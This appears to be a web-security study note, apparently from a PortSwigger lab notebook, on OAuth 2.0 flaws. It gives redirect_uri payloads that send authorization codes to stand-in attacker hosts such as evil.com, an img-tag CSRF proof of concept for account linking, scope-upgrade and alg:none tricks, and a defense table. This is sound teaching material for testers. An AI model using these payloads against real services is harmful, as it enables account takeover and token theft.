# 🔓 OAuth 2.0 Authentication Flaws
> 🏛️ [[🏛️ HOME]]  ·  [[PortSwigger_WebSecurity/README|Web Security]]

> [!TLDR]
> **WHEN:** The app uses OAuth (often "Log in with…") and misconfigures the flow — `redirect_uri`, `state`, or token/code handling.
>
> **FLOW:** MAP FLOW → ABUSE redirect_uri → STEAL code/token → MISSING state = CSRF → ACCOUNT TAKEOVER
>
> **PRIMARY CHECKS:** `redirect_uri` tampering · missing/weak `state` · `scope` upgrade · implicit-flow token leak
>
> **GOAL:** Hijack the auth code/token → log in as the victim, or link your account to theirs.

---

## 🎯 OBJECTIVE

OAuth delegates authentication to a provider; the security lives in how the client app validates what comes back. The classic wins: redirect the authorization `code`/`token` to **your** server via a loose `redirect_uri`, or exploit a **missing `state`** parameter to force-link the victim's social login to your account. Both end in account takeover.

---

# 🔎 01 — MAP THE FLOW

> [!CHECK]
> In Burp, capture the `/authorization` request. Note:
> - `response_type` = `code` (auth-code flow) or `token` (implicit — token in URL fragment)
> - `redirect_uri`, `client_id`, `scope`, and whether `state` is present & verified

---

# 💥 02 — EXPLOITATION

## `redirect_uri` manipulation (steal the code/token)
```text
redirect_uri=https://evil.com                         # fully open redirect
redirect_uri=https://client.com.evil.com              # suffix/prefix trick
redirect_uri=https://client.com/callback/../../evil   # path traversal
redirect_uri=https://client.com/callback?x=.evil.com  # parameter/fragment games
redirect_uri=https://client.com/legit&redirect=evil   # chained open redirect on client
```
If the code lands on your host (Referer leak, open redirect, or direct), replay it at the token endpoint.

## Missing `state` → CSRF account linking
> [!WHEN]
> No `state` (or it isn't validated). Capture *your* OAuth callback (`?code=...`), then deliver that URL to a logged-in victim — their account gets linked to your social identity → you log in as them.
```html
<img src="https://client.com/oauth/callback?code=YOUR_CODE">
```

## Implicit-flow token leakage
> [!WHEN]
> `response_type=token` → access token sits in the URL **fragment**; leaks via Referer, history, or a redirect you control.

## Scope / consent abuse
```text
scope=openid email → add profile, contacts, offline_access
re-request with a broader scope; if no re-consent is forced, you've upgraded access
```

## Other
```text
- Reusable / non-expiring authorization codes (replay)
- Pre-registered redirect not enforced → any URI accepted
- OpenID: unsigned/none-signed id_token, or swap the email claim
```

---

# 🧪 03 — VERIFICATION

> [!SUCCESS]
> You receive the victim's `code`/`token` on your server and exchange it for their session, or the CSRF link makes the victim's account controllable via your social login. Confirm access to the victim's authenticated area.

---

# 🛡️ 04 — DEFENSE

| Control | Why |
|---|---|
| Strict `redirect_uri` allowlist | Exact-match pre-registered URIs only |
| Mandatory, verified `state` | Per-request, unguessable, checked on return |
| Prefer auth-code + PKCE | Avoid implicit flow; bind code to client |
| Short-lived, single-use codes | Prevent replay |
| Validate `id_token` signature + claims | No `alg:none`; check `aud`/`iss`/`email_verified` |

---

# ⚡ 05 — QUICK REFERENCE

| Flaw | Test |
|---|---|
| redirect_uri | swap to evil host / suffix / traversal |
| missing state | replay your callback URL at a logged-in victim |
| implicit token | grab token from URL fragment / Referer |
| scope | re-request broader scope, check re-consent |
| code reuse | replay a used `code` |

---

# 🧠 06 — MUST REMEMBER

> [!ABSTRACT]
> **Two bugs cause most OAuth takeovers: a loose `redirect_uri` and a missing `state`.** The first lets you steal the authorization code/token; the second lets you CSRF-link a victim's provider identity to your account. Always test exact-match on `redirect_uri` and whether `state` is actually *verified* on return — presence isn't enough.

---

# 🧰 OPERATOR ARSENAL

### redirect_uri probe bank
```text
redirect_uri=https://evil.oast.site
redirect_uri=https://client.com.evil.site
redirect_uri=https://client.com@evil.site
redirect_uri=https://client.com/callback/../../oauth/evil
redirect_uri=https://client.com/callback%23@evil.site
redirect_uri=https://client.com/callback?next=https://evil.site   (open-redirect chain)
```
### Steal-the-code PoC (missing state → CSRF account link)
```html
<!-- deliver to a logged-in victim; links their provider identity to your code -->
<img src="https://client.com/oauth/callback?code=YOUR_LEAKED_CODE">
```
### Implicit-flow token grab
```text
response_type=token → token in URL #fragment → leaks via Referer / history / your redirect
```

# ✅ ENGAGEMENT CHECKLIST
> [!CHECK]
> - [ ] Mapped flow (code vs implicit) and all params
> - [ ] redirect_uri: exact-match enforced? tried host/suffix/@/traversal tricks
> - [ ] `state` present AND verified on return? (missing → CSRF link)
> - [ ] Code single-use & short-lived? tried replay
> - [ ] id_token signature/claims validated? (`alg:none`, email swap)

---
> [!INFO] 🗂️ Navigation
> 🏛️ Home → [[🏛️ HOME]]  ·  [[PortSwigger_WebSecurity/README|Web Security]]
